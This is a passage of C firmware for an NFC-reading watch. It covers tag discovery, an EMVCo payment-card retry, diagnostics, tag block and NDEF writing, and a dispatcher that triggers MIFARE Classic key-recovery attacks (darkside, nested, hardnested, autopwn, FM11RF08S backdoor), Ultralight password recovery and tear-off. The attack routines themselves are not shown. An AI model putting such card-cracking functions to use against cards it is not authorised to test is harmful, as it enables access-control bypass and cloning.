        if (s_nfc->rfalNfcbPollerCheckPresence(RFAL_NFCB_SENS_CMD_ALLB_REQ, RFAL_NFCB_SLOT_NUM_1, &sensb, &sensbLen) == ERR_NONE
            && sensbLen > 0) {
            char uidstr[3 * RFAL_NFCB_NFCID0_LEN + 1];
            uid_to_str(sensb.nfcid0, RFAL_NFCB_NFCID0_LEN, uidstr, sizeof uidstr);
            s_card_present = 1;
            ESP_LOGW(TAG, "scan diag: NFC-B present, PUPI=%s — ISO14443-B card (read not completed)", uidstr);
            snprintf(rd, sizeof rd, "Card detected (NFC-B) \xC2\xB7 UID %s \xC2\xB7 couldn't complete the read", uidstr);
            publish_readout(rd);
            s_reader->rfalFieldOff();
            return;
        }
    }

    /* ---- NFC-V (ISO15693) ---- */
    if (s_nfc->rfalNfcvPollerInitialize() == ERR_NONE) {
        rfalNfcvInventoryRes inv;  memset(&inv, 0, sizeof inv);
        if (s_nfc->rfalNfcvPollerCheckPresence(&inv) == ERR_NONE) {
            char uidstr[3 * RFAL_NFCV_UID_LEN + 1];
            uid_to_str(inv.UID, RFAL_NFCV_UID_LEN, uidstr, sizeof uidstr);
            s_card_present = 1;
            ESP_LOGW(TAG, "scan diag: NFC-V present, UID=%s — ISO15693 tag (read not completed)", uidstr);
            snprintf(rd, sizeof rd, "Card detected (NFC-V) \xC2\xB7 UID %s \xC2\xB7 couldn't complete the read", uidstr);
            publish_readout(rd);
            s_reader->rfalFieldOff();
            return;
        }
    }

    /* ---- NFC-F (FeliCa) ---- */
    if (s_nfc->rfalNfcfPollerInitialize(RFAL_BR_212) == ERR_NONE) {
        if (s_nfc->rfalNfcfPollerCheckPresence() == ERR_NONE) {
            s_card_present = 1;
            ESP_LOGW(TAG, "scan diag: NFC-F present — FeliCa card (read not completed)");
            publish_readout("Card detected (NFC-F, FeliCa) \xC2\xB7 couldn't complete the read");
            s_reader->rfalFieldOff();
            return;
        }
    }

    /* Nothing answered any HF technology. */
    s_card_present = 0;
    ESP_LOGW(TAG, "scan diag: no reply on NFC-A/B/V/F (maxState=%d) — DETECTION: nothing in the field "
                  "(weak coupling / card unpowered / unsupported tech)", maxState);
    publish_readout("Place a tag against the front of the watch\xE2\x80\xA6");
    s_reader->rfalFieldOff();
}

/* Wave-4-A — one extra discovery pass in EMVCo compliance mode, run ONLY when the NFC-Forum-mode pass
 * saw a tag answer anticollision but could not finish activation (the picky payment-card signature:
 * some US bank debit / Discover). EMVCo mode wakes the card with WUPA and is more tolerant during
 * collision resolution (rfalNfcaPollerFullCollisionResolution relaxes CRC/framing/parity handling for
 * EMV), so a card the strict NFC-Forum pass dropped can still activate here. On success the card is
 * routed through the same tested identify_and_read() path, so the read proceeds normally. Bounded: a
 * short window (the card is already present), A/B techs only, single device. Zero effect on the normal
 * success path — this runs only after read_one's main pass already gave up. */
static bool read_one_emv_pass(uint16_t durMs, bool mark_reading)
{
    if (s_nfc == NULL) { return false; }

    /* Clear the half-finished activation from the NFC-Forum-mode pass before re-discovering. */
    s_nfc->rfalNfcDeactivate(false);
    for (int i = 0; i < 6; i++) { s_nfc->rfalNfcWorker(); vTaskDelay(pdMS_TO_TICKS(1)); }

    uint16_t emvDur = (durMs > 400U) ? 400U : durMs;   /* card is already in the field — activate fast */

    rfalNfcDiscoverParam disc;
    memset(&disc, 0, sizeof disc);
    disc.compMode      = RFAL_COMPLIANCE_MODE_EMV;
    disc.techs2Find    = RFAL_NFC_POLL_TECH_A | RFAL_NFC_POLL_TECH_B;   /* payment cards are NFC-A/-B */
    disc.totalDuration = emvDur;
    disc.devLimit      = 1;
    disc.nfcfBR        = RFAL_BR_212;                  /* unused (no TECH_F) but keep the field valid */
    disc.notifyCb      = NULL;
    if (s_nfc->rfalNfcDiscover(&disc) != ERR_NONE) { return false; }

    bool found = false;
    uint32_t deadline = xTaskGetTickCount() + pdMS_TO_TICKS((uint32_t)emvDur + 200U);
    while ((int32_t)(xTaskGetTickCount() - deadline) < 0) {
        s_nfc->rfalNfcWorker();
        if ((int)s_nfc->rfalNfcGetState() == (int)RFAL_NFC_STATE_ACTIVATED) {
            rfalNfcDevice *dev = NULL;
            if (s_nfc->rfalNfcGetActiveDevice(&dev) == ERR_NONE && dev != NULL) {
                if (mark_reading) {
                    set_scan_state(NOCSIF_NFC_SCAN_READING);
                    publish_status("read");
                    publish_readout("Reading\xE2\x80\xA6");
                }
                ESP_LOGW(TAG, "scan: NFC-Forum-mode activation failed; EMVCo-mode retry ACTIVATED it");
                identify_and_read(dev);
                found = true;
            }
            break;
        }
        vTaskDelay(pdMS_TO_TICKS(2));
    }
    return found;
}

/* One universal discovery cycle (all HF techs). If a tag activates, gather it fully.
 * Returns true if a tag was activated. Assumes bring-up done + the SD lock held. */
static bool read_one(uint16_t durMs, bool mark_reading)
{
    rfalNfcDiscoverParam disc;
    memset(&disc, 0, sizeof disc);
    disc.compMode      = RFAL_COMPLIANCE_MODE_NFC;
    disc.techs2Find    = RFAL_NFC_POLL_TECH_A | RFAL_NFC_POLL_TECH_B |
                         RFAL_NFC_POLL_TECH_F | RFAL_NFC_POLL_TECH_V |
                         RFAL_NFC_POLL_TECH_ST25TB;
    disc.totalDuration = durMs;
    disc.devLimit      = 1;
    disc.nfcfBR        = RFAL_BR_212;    /* required whenever TECH_F is requested */
    disc.notifyCb      = NULL;

    if (s_nfc->rfalNfcDiscover(&disc) != ERR_NONE) { return false; }

    bool found = false;
    int  maxState  = (int)RFAL_NFC_STATE_IDLE;  /* highest state seen this window                  */
    int  maxPoll   = (int)RFAL_NFC_STATE_IDLE;  /* highest POLL-phase state (10..13) seen           */
    bool tech_seen = false;                     /* a technology was detected (reached colavoidance) */
    uint32_t deadline = xTaskGetTickCount() + pdMS_TO_TICKS((uint32_t)durMs + 200U);
    while ((int32_t)(xTaskGetTickCount() - deadline) < 0) {
        s_nfc->rfalNfcWorker();
        int st = (int)s_nfc->rfalNfcGetState();
        if (st > maxState) maxState = st;
        /* POLL_COLAVOIDANCE(11)/SELECT(12)/ACTIVATION(13) are entered ONLY after the poller
         * detected at least one technology, so reaching them proves a tag answered REQA/anticoll. */
        if (st >= (int)RFAL_NFC_STATE_POLL_TECHDETECT && st <= (int)RFAL_NFC_STATE_POLL_ACTIVATION) {
            if (st > maxPoll) maxPoll = st;
            if (st >= (int)RFAL_NFC_STATE_POLL_COLAVOIDANCE) tech_seen = true;
        }
        if (st == (int)RFAL_NFC_STATE_ACTIVATED) {
            rfalNfcDevice *dev = NULL;
            if (s_nfc->rfalNfcGetActiveDevice(&dev) == ERR_NONE && dev != NULL) {
                if (mark_reading) {
                    set_scan_state(NOCSIF_NFC_SCAN_READING);
                    publish_status("read");
                    publish_readout("Reading\xE2\x80\xA6");
                }
                identify_and_read(dev);
                found = true;
            }
            break;
        }
        vTaskDelay(pdMS_TO_TICKS(2));
    }

    /* PC1 — iCLASS / PicoPass is invisible to rfalNfcDiscover (it never answers the ISO15693
     * INVENTORY), so if the standard sweep saw nothing (tech_seen false), probe for it with its
     * own field + PicoPass mode before giving up. A real NFC-A/B/F/V tag that merely failed
     * activation (tech_seen true) is NOT iClass, so we skip the probe in that case. */
    if (!found && !tech_seen) {
        found = iclass_probe_read(mark_reading);
    }

    /* Wave-4-A hardening: a tag answered anticollision but NFC-Forum-mode activation failed
     * (tech_seen) — the EMV/ISO-DEP payment-card signature (e.g. some US bank debit / Discover that
     * never reach "Reading…"). Retry the whole discovery ONCE in EMVCo compliance mode, which is more
     * tolerant during collision resolution. Only on this failure path; the tested identify flow reads
     * the card normally on success. (maxPoll is still logged in the diag below if this also fails.) */
    if (!found && tech_seen) {
        found = read_one_emv_pass(durMs, mark_reading);
    }

    /* NocSif presence probe (throttled ~1/s). When a read still failed, drive each poller (NFC-A/B/V/F)
     * directly to capture the ground truth the high-level state machine hides — tech / ATQA / SAK / UID
     * / cascade / ISO-DEP — so the owner's next tap pins the drop to DETECTION, ANTICOLLISION, or
     * (ISO-DEP) ACTIVATION, and so the Read screen shows "Card detected (type) · UID …" rather than
     * silently waiting. Sets s_card_present. Leaves the field off; the throttle keeps a card held in the
     * field from spamming the log or hogging the SD/SPI bus. */
    if (!found) {
        static uint32_t s_last_diag;
        uint32_t now = xTaskGetTickCount();
        if (s_last_diag == 0 || (int32_t)(now - s_last_diag) > (int32_t)pdMS_TO_TICKS(1000)) {
            s_last_diag = now;
            (void)maxPoll;                 /* state-machine phase is superseded by the live probe below */
            nfc_presence_diag(maxState);
        }
    }

    /* Stop the field + return to idle; pump the worker so deactivation completes. */
    s_nfc->rfalNfcDeactivate(false);
    for (int i = 0; i < 8; i++) { s_nfc->rfalNfcWorker(); vTaskDelay(pdMS_TO_TICKS(1)); }
    return found;
}

static void do_read(void)
{
    /* P3 solve / mfkey32 self-test: pure computation (no RF/SPI/flash), so handle it up front and
     * return WITHOUT taking the shared-SPI lock — a multi-second recovery must not hold SD/NFC off. */
    if (s_solve_selftest_req) {
        s_solve_selftest_req = false;
        classic_reader_solve_selftest();
        return;
    }
    if (s_solve_req) {
        s_solve_req = false;
        classic_reader_solve();
        return;
    }
    if (s_emu_selftest_req) {           /* W5-E2 responder cipher known-answer test (pure compute, no lock) */
        s_emu_selftest_req = false;
        char m[128];
        bool ok = RfalMf1Class::emuSelfTest(m, sizeof m);
        ESP_LOGW(TAG, "%s", m);
        publish_readout(m);
        publish_status(ok ? "ok" : "err");
        return;
    }
    if (s_nested_selftest_req) {        /* nested solver known-answer self-test (pure compute, no lock) */
        s_nested_selftest_req = false;
        classic_nested_selftest();
        return;
    }
    if (s_darkside_selftest_req) {      /* darkside (TL16) known-answer self-test — ~105 s pure compute, no lock.
                                         * Runs here on the NFC worker (not inline on the bridge/LVGL task) so the
                                         * long key search can never starve LVGL and trip the task-watchdog. */
        s_darkside_selftest_req = false;
        bool ok = nocsif_darkside_selftest();   /* logs its own "selftest: PASS/FAIL" over serial */
        publish_readout(ok ? "darkside solver self-test: PASS" : "darkside solver self-test: FAIL");
        publish_status(ok ? "ok" : "err");
        return;
    }

    bool selftest = s_selftest_req;
    s_selftest_req = false;
    bool aat = s_aat_req;
    s_aat_req = false;
    bool aat2 = s_aat2_req;            /* range diagnostics (bridge `test aat2|nfcreg|fieldmeter|tune`) */
    s_aat2_req = false;
    bool regsweep = s_regsweep_req;
    s_regsweep_req = false;
    bool fmeter = s_fmeter_req;
    s_fmeter_req = false;
    bool tune = s_tune_req;
    s_tune_req = false;
    bool capture = s_capture_req;
    s_capture_req = false;
    bool nested = s_nested_req;      /* consumed by identify_and_read during the scan; cleared below */
    bool nested_rec = s_nested_recover_req; /* TL3/TL4 nested key recovery; consumed + cleared below */
    bool autopwn = s_autopwn_req;    /* TL18 autopwn (dict -> nested); consumed + cleared below */
    bool darkside_rf = s_darkside_rf_req; /* TL16 darkside straight at the card; consumed + cleared below */
    bool fm11 = s_fm11_req;          /* Fudan backdoor dump + static-nested; consumed + cleared below */
    bool ul_pwd  = s_ul_pwd_req;     /* UL PWD_AUTH recovery; consumed in identify_and_read, cleared below */
    bool ul_tear = s_ul_tear_req;    /* UL EEPROM tear-off;    consumed in identify_and_read, cleared below */
    bool hardnested = s_hardnested_req; /* TL5 hardnested nonce collection; consumed + cleared below */
    if (nested_rec) { s_nested_state = (int)NOCSIF_NFC_NESTED_RUNNING; }
    if (autopwn)    { s_autopwn_state = (int)NOCSIF_NFC_AUTOPWN_RUNNING; }
    if (ul_pwd)     { s_ul_pwd_state  = (int)NOCSIF_NFC_UL_RUNNING; }
    if (ul_tear)    { s_ul_tear_state = (int)NOCSIF_NFC_UL_RUNNING; }
    if (hardnested) { s_hardnested_state = (int)NOCSIF_NFC_HARDNESTED_RUNNING; }

    publish_status("scan");
    publish_readout(aat ? "NFC AAT sweep\xE2\x80\xA6" : capture ? "NFC reader capture\xE2\x80\xA6" :
                    autopwn ? "NFC autopwn\xE2\x80\xA6" :
                    darkside_rf ? "NFC darkside\xE2\x80\xA6" :
                    fm11 ? "NFC FM11RF08S backdoor flow\xE2\x80\xA6" :
                    ul_pwd ? "NFC UL password\xE2\x80\xA6" :
                    ul_tear ? "NFC UL tear-off\xE2\x80\xA6" :
                    hardnested ? "NFC hardnested collect\xE2\x80\xA6" :
                    nested_rec ? "NFC nested recovery\xE2\x80\xA6" :
                    nested ? "NFC nested probe\xE2\x80\xA6" :
                    selftest ? "NFC self-test\xE2\x80\xA6" : "Scanning\xE2\x80\xA6");

    if (!nocsif_sdcard_lock(1500)) {
        ESP_LOGW(TAG, "read: could not take the shared-SPI lock");
        publish_status("busy");
        publish_readout("SPI bus busy — try again.");
        return;
    }

    if (!s_brought_up) {
        bring_up();
    }
    if (s_brought_up) {
        if (aat) {
            /* AAT antenna sweep (bridge `test aat`): manages its own field + caps; no normal read. */
            hw_aat_sweep();
        } else if (aat2) {
            hw_aat2_sweep();
        } else if (regsweep) {
            hw_reg_sweep();
        } else if (fmeter) {
            hw_field_meter(s_fmeter_s);
        } else if (tune) {
            /* Runtime overrides: chip-level registers now; RX-gain overrides take effect the next time RFAL
             * applies an analog config (next read or the next emulation listen window). */
            nfc_tune_apply_chip(s_reader);
            nfc_log_regs(s_reader, "tune");
        } else if (capture) {
            /* Reader-auth capture (bridge `test capture`): listen/card-emulation mode; no normal read. */
            classic_reader_capture();
        } else {
            /* Self-test path (nocsif_nfc_request_selftest / boot -DNOCSIF_NFC_BOOT_SELFTEST=1):
             * run the RF front-end / antenna health check, then still attempt a real read so a
             * healthy unit also reports a tag if one is present. Normal reads skip the test. */
            if (selftest) {
                hw_selftest();
            }
            bool found = read_one(NFC_DISCOVER_MS, false);
            /* Energizing and reading a tag is unanswerable proof the RF front-end radiates — upgrade a
             * self-test verdict to OK regardless of the register-level handshake result above. */
            if (selftest && found) {
                s_test_result = NOCSIF_NFC_TEST_OK;
            }
            if (!found && !selftest && !nested && !nested_rec && !autopwn && !darkside_rf && !fm11 && !ul_pwd && !ul_tear && !hardnested) {
                publish_status("none");
                publish_readout("No tag in field. Hold a tag to the front and tap again.");
            }
            /* UL attacks only run inside the Type-2 branch; if that branch never executed (no tag, or
             * a non-Type-2 tag), the state is still RUNNING — finish it here with a plain verdict. */
            if (ul_pwd && s_ul_pwd_state == (int)NOCSIF_NFC_UL_RUNNING) {
                s_ul_pwd_state = (int)NOCSIF_NFC_UL_NOCARD;
                snprintf(s_ul_pwd.msg, sizeof s_ul_pwd.msg, "%s",
                         found ? "Tag in field is not a UL / NTAG (Type-2) tag."
                               : "No UL / NTAG tag in field — hold one to the front.");
                publish_status("none");
                publish_readout(s_ul_pwd.msg);
            }
            if (ul_tear && s_ul_tear_state == (int)NOCSIF_NFC_UL_RUNNING) {
                s_ul_tear_state = (int)NOCSIF_NFC_UL_NOCARD;
                snprintf(s_ul_tear.msg, sizeof s_ul_tear.msg, "%s",
                         found ? "Tag in field is not a UL / NTAG (Type-2) tag."
                               : "No UL / NTAG tag in field — hold one to the front.");
                publish_status("none");
                publish_readout(s_ul_tear.msg);
            }
            if (!found && fm11) {
                publish_status("none");
                snprintf(s_fm11_res.verdict, sizeof s_fm11_res.verdict,
                         "No MIFARE Classic in field — hold one to the front.");
                publish_readout(s_fm11_res.verdict);
            }
            if (!found && nested) {
                publish_status("none");
                publish_readout("Nested probe: no MIFARE Classic in field.");
            }
            /* nested armed but classic_nested_recover never engaged a Classic (no card, or a non-Classic
             * tag) -> state still RUNNING. Flag no_card + mark NOCARD so the op screen's wait loop keeps
             * searching and re-arms until a Classic lands (mirrors autopwn). A Classic that engaged but
             * lacked an anchor key marks NOCARD from inside the run with no_card=false, so it won't loop. */
            if (nested_rec && s_nested_state == (int)NOCSIF_NFC_NESTED_RUNNING) {
                publish_status("none");
                s_nested.no_card       = true;
                s_nested.sectors_total = 0;   /* nothing engaged -> the op screen shows "Searching", not progress */
                nested_finish("No MIFARE Classic in field — hold one to the front.",
                              (int)NOCSIF_NFC_NESTED_NOCARD);
            }
            /* autopwn armed but classic_autopwn never ran (no card, or a non-Classic tag) -> the state is
             * still RUNNING. Mark NOCARD (like the UL paths above) so the op screen's wait loop knows to
             * keep searching and re-arm until a Classic actually lands. */
            if (autopwn && s_autopwn_state == (int)NOCSIF_NFC_AUTOPWN_RUNNING) {
                publish_status("none");
                snprintf(s_autopwn.verdict, sizeof s_autopwn.verdict,
                         "No MIFARE Classic in field — hold one to the front.");
                s_autopwn_state = (int)NOCSIF_NFC_AUTOPWN_NOCARD;
                publish_readout(s_autopwn.verdict);
            }
            if (!found && darkside_rf) {
                publish_status("none");
                publish_readout("Darkside: no MIFARE Classic in field — hold one to the front.");
            }
            if (!found && hardnested) {
                publish_status("none");
                s_hardnested_state = (int)NOCSIF_NFC_HARDNESTED_NOCARD;
                publish_readout("Hardnested: no MIFARE Classic in field — hold one to the front.");
            }
        }
    }
    s_nested_req = false;            /* one-shot, whether or not a tag was present */
    s_nested_recover_req = false;    /* one-shot (see classic_nested_recover)       */
    s_autopwn_req = false;           /* one-shot (see classic_autopwn)              */
    s_darkside_rf_req = false;       /* one-shot (see classic_darkside_run)         */
    s_fm11_req = false;              /* one-shot (see classic_fm11_run)              */
    s_ul_pwd_req = false;            /* one-shot (consumed by ul_pwd_run)           */
    s_ul_tear_req = false;           /* one-shot (consumed by ul_tear_run)          */
    s_hardnested_req = false;        /* one-shot (see classic_hardnested_collect)   */

    nocsif_sdcard_unlock();

    /* K2 — now the shared SD/SPI lock is free: fold any keys this read recovered into the dictionary +
     * the bound record's key blob (keydict's SD mirror / nfc_store NVS would otherwise re-enter it). */
    nfc_keys_flush();
}

/* ====================================================================================
 * WR12 / WR13 / WR17 — tag write engine.
 *
 * A write is the mirror of a read: discover + activate whatever tag is in the field, then
 * push the staged bytes block-by-block with the family's WRITE primitive and (WR17) read
 * each block back to confirm it. Runs on the worker, under the SD lock, from do_write().
 * The two families wired for a block dump on the read side are the two writable here:
 *   - NFC-A T2T (NTAG / Ultralight): rfalT2TPollerWrite (WRITE 0xA2), 4-byte pages.
 *   - NFC-V (ISO15693):              rfalNfcvPollerWriteSingleBlock (0x21).
 * ==================================================================================== */

/* Finalise s_wr once the per-block loop has filled written/verified, and publish a readout. */
static void write_finish(void)
{
    s_wr.verify = s_wr_verify;
    s_wr.all_ok = (s_wr.written == s_wr.requested) &&
                  (!s_wr_verify || s_wr.verified == s_wr.requested);
    if (s_wr.written == 0) {
        snprintf(s_wr.message, sizeof s_wr.message, "Write rejected (locked / read-only?).");
    } else if (s_wr_verify && s_wr.verified < s_wr.written) {
        snprintf(s_wr.message, sizeof s_wr.message, "Wrote %d/%d \xC2\xB7 verify failed at block %d",
                 s_wr.written, s_wr.requested, (int)s_wr.fail_block);
    } else if (s_wr.written < s_wr.requested) {
        snprintf(s_wr.message, sizeof s_wr.message, "Wrote %d/%d \xC2\xB7 stopped at block %d",
                 s_wr.written, s_wr.requested, (int)s_wr.fail_block);
    } else if (s_wr_verify) {
        snprintf(s_wr.message, sizeof s_wr.message, "Wrote + verified %d block%s.",
                 s_wr.written, s_wr.written == 1 ? "" : "s");
    } else {
        snprintf(s_wr.message, sizeof s_wr.message, "Wrote %d block%s.",
                 s_wr.written, s_wr.written == 1 ? "" : "s");
    }
    s_wr_state = (int)NOCSIF_NFC_WR_DONE;
    publish_status(s_wr.all_ok ? "ok" : "wr?");
    publish_readout(s_wr.message);
    ESP_LOGW(TAG, "WRITE DONE: %s (req=%d wrote=%d verified=%d fail_blk=%d)",
             s_wr.message, s_wr.requested, s_wr.written, s_wr.verified, (int)s_wr.fail_block);
}

/* T2T (NTAG / Ultralight) page write. Each page is 4 bytes; verify reads the page back
 * (rfalT2TPollerRead returns 16 B = 4 pages from the start page) and compares the first 4. */
static void write_t2t(void)
{
    int written = 0, verified = 0;
    for (uint8_t i = 0; i < s_wr_n; i++) {
        uint8_t        page = (uint8_t)(s_wr_first + i);
        const uint8_t *src  = s_wr_data + (size_t)i * 4U;   /* T2T block size is always 4 */
        ReturnCode e = s_nfc->rfalT2TPollerWrite(page, src);
        ESP_LOGW(TAG, "  T2T WRITE page %u -> %02X%02X%02X%02X : %d",
                 page, src[0], src[1], src[2], src[3], (int)e);
        if (e != ERR_NONE) { if (s_wr.fail_block < 0) { s_wr.fail_block = (int8_t)page; } continue; }
        written++;
        if (s_wr_verify) {
            vTaskDelay(pdMS_TO_TICKS(3));                   /* let the page programming settle */
            uint8_t rx[16]; uint16_t rcv = 0;
            if (s_nfc->rfalT2TPollerRead(page, rx, sizeof rx, &rcv) == ERR_NONE && rcv >= 4 &&
                memcmp(rx, src, 4) == 0) {
                verified++;
            } else if (s_wr.fail_block < 0) {
                s_wr.fail_block = (int8_t)page;
            }
        }
    }
    s_wr.written  = written;
    s_wr.verified = verified;
    write_finish();
}

/* NFC-V (ISO15693) block write. blockLen = the tag's block size (usually 4). Addressed mode
 * (UID supplied), matching the proven nfcv_dump read path. Verify reads the block back; the
 * NFC-V response carries a leading status/flag byte, so the data starts at rx[1]. */
static void write_nfcv(const rfalNfcDevice *dev)
{
    const uint8_t *uid = dev->nfcid;
    uint8_t        bs  = s_wr_bs ? s_wr_bs : 4;
    int written = 0, verified = 0;
    for (uint8_t i = 0; i < s_wr_n; i++) {
        uint8_t        blk = (uint8_t)(s_wr_first + i);
        const uint8_t *src = s_wr_data + (size_t)i * bs;
        ReturnCode e = s_nfc->rfalNfcvPollerWriteSingleBlock((uint8_t)RFAL_NFCV_REQ_FLAG_DEFAULT, uid, blk, src, bs);
        ESP_LOGW(TAG, "  NFC-V WRITE block %u (%u B) : %d", blk, bs, (int)e);
        if (e != ERR_NONE) { if (s_wr.fail_block < 0) { s_wr.fail_block = (int8_t)blk; } continue; }
        written++;
        if (s_wr_verify) {
            vTaskDelay(pdMS_TO_TICKS(3));
            uint8_t rx[1 + NOCSIF_NFC_WR_BLOCK_MAX]; uint16_t rcv = 0;
            if (s_nfc->rfalNfcvPollerReadSingleBlock((uint8_t)RFAL_NFCV_REQ_FLAG_DEFAULT, uid, blk, rx, sizeof rx, &rcv) == ERR_NONE &&
                rcv >= (uint16_t)(bs + 1) && memcmp(rx + 1, src, bs) == 0) {
                verified++;
            } else if (s_wr.fail_block < 0) {
                s_wr.fail_block = (int8_t)blk;
            }
        }
    }
    s_wr.written  = written;
    s_wr.verified = verified;
    write_finish();
}

/* Dispatch a freshly-activated device to the right family writer, after a type sanity check.
 * A family / type mismatch (e.g. the editor staged a T2T write but a Classic tag is on the
 * antenna) is reported, not written. */
static void write_activated(const rfalNfcDevice *dev)
{
    s_wr.present = true;
    uint8_t ul = dev->nfcidLen; if (ul > NOCSIF_NFC_UID_MAX) { ul = NOCSIF_NFC_UID_MAX; }
    if (dev->nfcid != NULL) { memcpy(s_wr.uid, dev->nfcid, ul); }
    s_wr.uid_len = ul;

    if (s_wr_family == NOCSIF_NFC_FAM_A) {
        if (dev->type != RFAL_NFC_LISTEN_TYPE_NFCA) {
            snprintf(s_wr.message, sizeof s_wr.message, "Target is not an NFC-A tag.");
            s_wr_state = (int)NOCSIF_NFC_WR_ERROR; return;
        }
        uint8_t sak = dev->dev.nfca.selRes.sak;
        if ((sak & 0x20U) || (sak & 0x08U)) {   /* ISO-DEP / Type-4, or MIFARE Classic family */
            snprintf(s_wr.message, sizeof s_wr.message, "Target is not a page-write (T2T) tag.");
            s_wr_state = (int)NOCSIF_NFC_WR_ERROR; return;
        }
        write_t2t();
    } else if (s_wr_family == NOCSIF_NFC_FAM_V) {
        if (dev->type != RFAL_NFC_LISTEN_TYPE_NFCV) {
            snprintf(s_wr.message, sizeof s_wr.message, "Target is not an NFC-V tag.");
            s_wr_state = (int)NOCSIF_NFC_WR_ERROR; return;
        }
        write_nfcv(dev);
    } else {
        snprintf(s_wr.message, sizeof s_wr.message, "Write unsupported for this tag family.");
        s_wr_state = (int)NOCSIF_NFC_WR_ERROR;
    }
}

/* One discovery cycle restricted to the writable families; on activation, write the staged
 * span. Mirrors read_one but calls write_activated and never dumps. Assumes bring-up + SD lock. */
static void write_one(uint16_t durMs)
{
    rfalNfcDiscoverParam disc;
    memset(&disc, 0, sizeof disc);
    disc.compMode      = RFAL_COMPLIANCE_MODE_NFC;
    disc.techs2Find    = RFAL_NFC_POLL_TECH_A | RFAL_NFC_POLL_TECH_V;   /* T2T + NFC-V only */
    disc.totalDuration = durMs;
    disc.devLimit      = 1;
    disc.notifyCb      = NULL;

    if (s_nfc->rfalNfcDiscover(&disc) != ERR_NONE) {
        snprintf(s_wr.message, sizeof s_wr.message, "RF discover failed.");
        s_wr_state = (int)NOCSIF_NFC_WR_ERROR;
        return;
    }

    bool     handled  = false;
    uint32_t deadline = xTaskGetTickCount() + pdMS_TO_TICKS((uint32_t)durMs + 200U);
    while ((int32_t)(xTaskGetTickCount() - deadline) < 0) {
        s_nfc->rfalNfcWorker();
        if ((int)s_nfc->rfalNfcGetState() == (int)RFAL_NFC_STATE_ACTIVATED) {
            rfalNfcDevice *dev = NULL;
            if (s_nfc->rfalNfcGetActiveDevice(&dev) == ERR_NONE && dev != NULL) {
                write_activated(dev);
                handled = true;
            }
            break;
        }
        vTaskDelay(pdMS_TO_TICKS(2));
    }

    s_nfc->rfalNfcDeactivate(false);
    for (int i = 0; i < 8; i++) { s_nfc->rfalNfcWorker(); vTaskDelay(pdMS_TO_TICKS(1)); }

    if (!handled && s_wr_state == (int)NOCSIF_NFC_WR_BUSY) {
        snprintf(s_wr.message, sizeof s_wr.message, "No writable tag in field. Hold it still and retry.");
        s_wr_state = (int)NOCSIF_NFC_WR_ERROR;
        publish_status("none");
    }
}

/* Consume one staged write request (nocsif_nfc_write_blocks -> s_write_req). */
static void do_write(void)
{
    s_write_req = false;

    memset(&s_wr, 0, sizeof s_wr);
    s_wr.fail_block = -1;
    s_wr.requested  = s_wr_n;
    s_wr_state      = (int)NOCSIF_NFC_WR_BUSY;

    publish_status("write");
    publish_readout("Writing\xE2\x80\xA6 hold the tag still.");

    if (!nocsif_sdcard_lock(1500)) {
        ESP_LOGW(TAG, "write: could not take the shared-SPI lock");
        snprintf(s_wr.message, sizeof s_wr.message, "SPI bus busy — try again.");
        s_wr_state = (int)NOCSIF_NFC_WR_ERROR;
        publish_status("busy");
        return;
    }

    if (!s_brought_up) { bring_up(); }
    if (!s_brought_up) {
        snprintf(s_wr.message, sizeof s_wr.message, "NFC bring-up failed.");
        s_wr_state = (int)NOCSIF_NFC_WR_ERROR;
        nocsif_sdcard_unlock();
        return;
    }

    write_one(NFC_DISCOVER_MS);

    nocsif_sdcard_unlock();
}

/* ====================================================================================
 * WR5 / WR6 / WR7 / WR8 / WR19 — NDEF compose-write.
 *
 * The UI composes an NDEF message (ndef.c) and stages it via nocsif_nfc_ndef_write(); do_ndef()
 * discovers a writable tag, wraps the message for that tag and writes + verifies it, publishing
 * into the shared s_wr result (so the UI polls the same write-state getters as the block editor):
 *   - T2T (NTAG / Ultralight): wrap as the NDEF-Message TLV (03 len .. FE) and page-write from
 *     page 4, synthesising a Capability Container if the tag has none.
 *   - NFC-V (Type-5): the same TLV, block-written after the tag's CC (requires an NDEF-formatted
 *     tag — a tag with no CC is reported rather than guessed).
 *   - Type-4 (DESFire / NTAG424) over ISO-DEP (WR19): UPDATE BINARY into the NDEF file.
 * Runs on the worker under the SD lock, like do_write. ==================================== */

/* Build the T2T/NFC-V NDEF-Message TLV image: 03 <len> <message> FE, zero-padded up to `align`
 * bytes (a page/block). `len` < 0xFF uses the 1-byte length field; else the 3-byte (FF hi lo) form.
 * Returns the image length, or 0 if it does not fit `cap`. */
static size_t ndef_tlv_image(const uint8_t *msg, uint16_t len, uint8_t align, uint8_t *img, size_t cap)
{
    size_t i = 0;
    if (cap < 2) { return 0; }
    img[i++] = 0x03;                                   /* NDEF Message TLV tag */
    if (len < 0xFF) {
        img[i++] = (uint8_t)len;
    } else {
        if (i + 3 > cap) { return 0; }
        img[i++] = 0xFF; img[i++] = (uint8_t)(len >> 8); img[i++] = (uint8_t)(len & 0xFF);
    }
    if (i + (size_t)len + 1 > cap) { return 0; }
    memcpy(img + i, msg, len); i += len;
    img[i++] = 0xFE;                                   /* Terminator TLV */
    while (align && (i % align) != 0) { if (i >= cap) { return 0; } img[i++] = 0x00; }
    return i;
}

/* Report an NDEF-write failure uniformly (message + ERROR state + readout). */
static void ndef_err(const char *msg, const char *status)
{
    snprintf(s_wr.message, sizeof s_wr.message, "%s", msg);
    s_wr_state = (int)NOCSIF_NFC_WR_ERROR;
    if (status) { publish_status(status); }
    publish_readout(msg);
    ESP_LOGW(TAG, "NDEF WRITE: %s", msg);
}

/* Finalise s_wr after a writer filled written/verified and publish a plain-English outcome. */
static void ndef_finish(int req_units, int written, int verified, uint16_t msg_bytes)
{
    s_wr.requested = req_units;
    s_wr.written   = written;
    s_wr.verified  = verified;
    s_wr.verify    = s_ndef_verify;
    s_wr.all_ok    = (written == req_units) && (!s_ndef_verify || verified == req_units);
    if (written == 0) {
        snprintf(s_wr.message, sizeof s_wr.message, "NDEF write rejected (locked / read-only?).");
    } else if (s_ndef_verify && verified < written) {
        snprintf(s_wr.message, sizeof s_wr.message, "Wrote %u B \xC2\xB7 verify failed at block %d",
                 (unsigned)msg_bytes, (int)s_wr.fail_block);
    } else if (written < req_units) {
        snprintf(s_wr.message, sizeof s_wr.message, "Wrote %d/%d \xC2\xB7 stopped at block %d (tag full?)",
                 written, req_units, (int)s_wr.fail_block);
    } else if (s_ndef_verify) {
        snprintf(s_wr.message, sizeof s_wr.message, "Wrote + verified NDEF (%u B).", (unsigned)msg_bytes);
    } else {
        snprintf(s_wr.message, sizeof s_wr.message, "Wrote NDEF (%u B).", (unsigned)msg_bytes);
    }
    s_wr_state = (int)NOCSIF_NFC_WR_DONE;
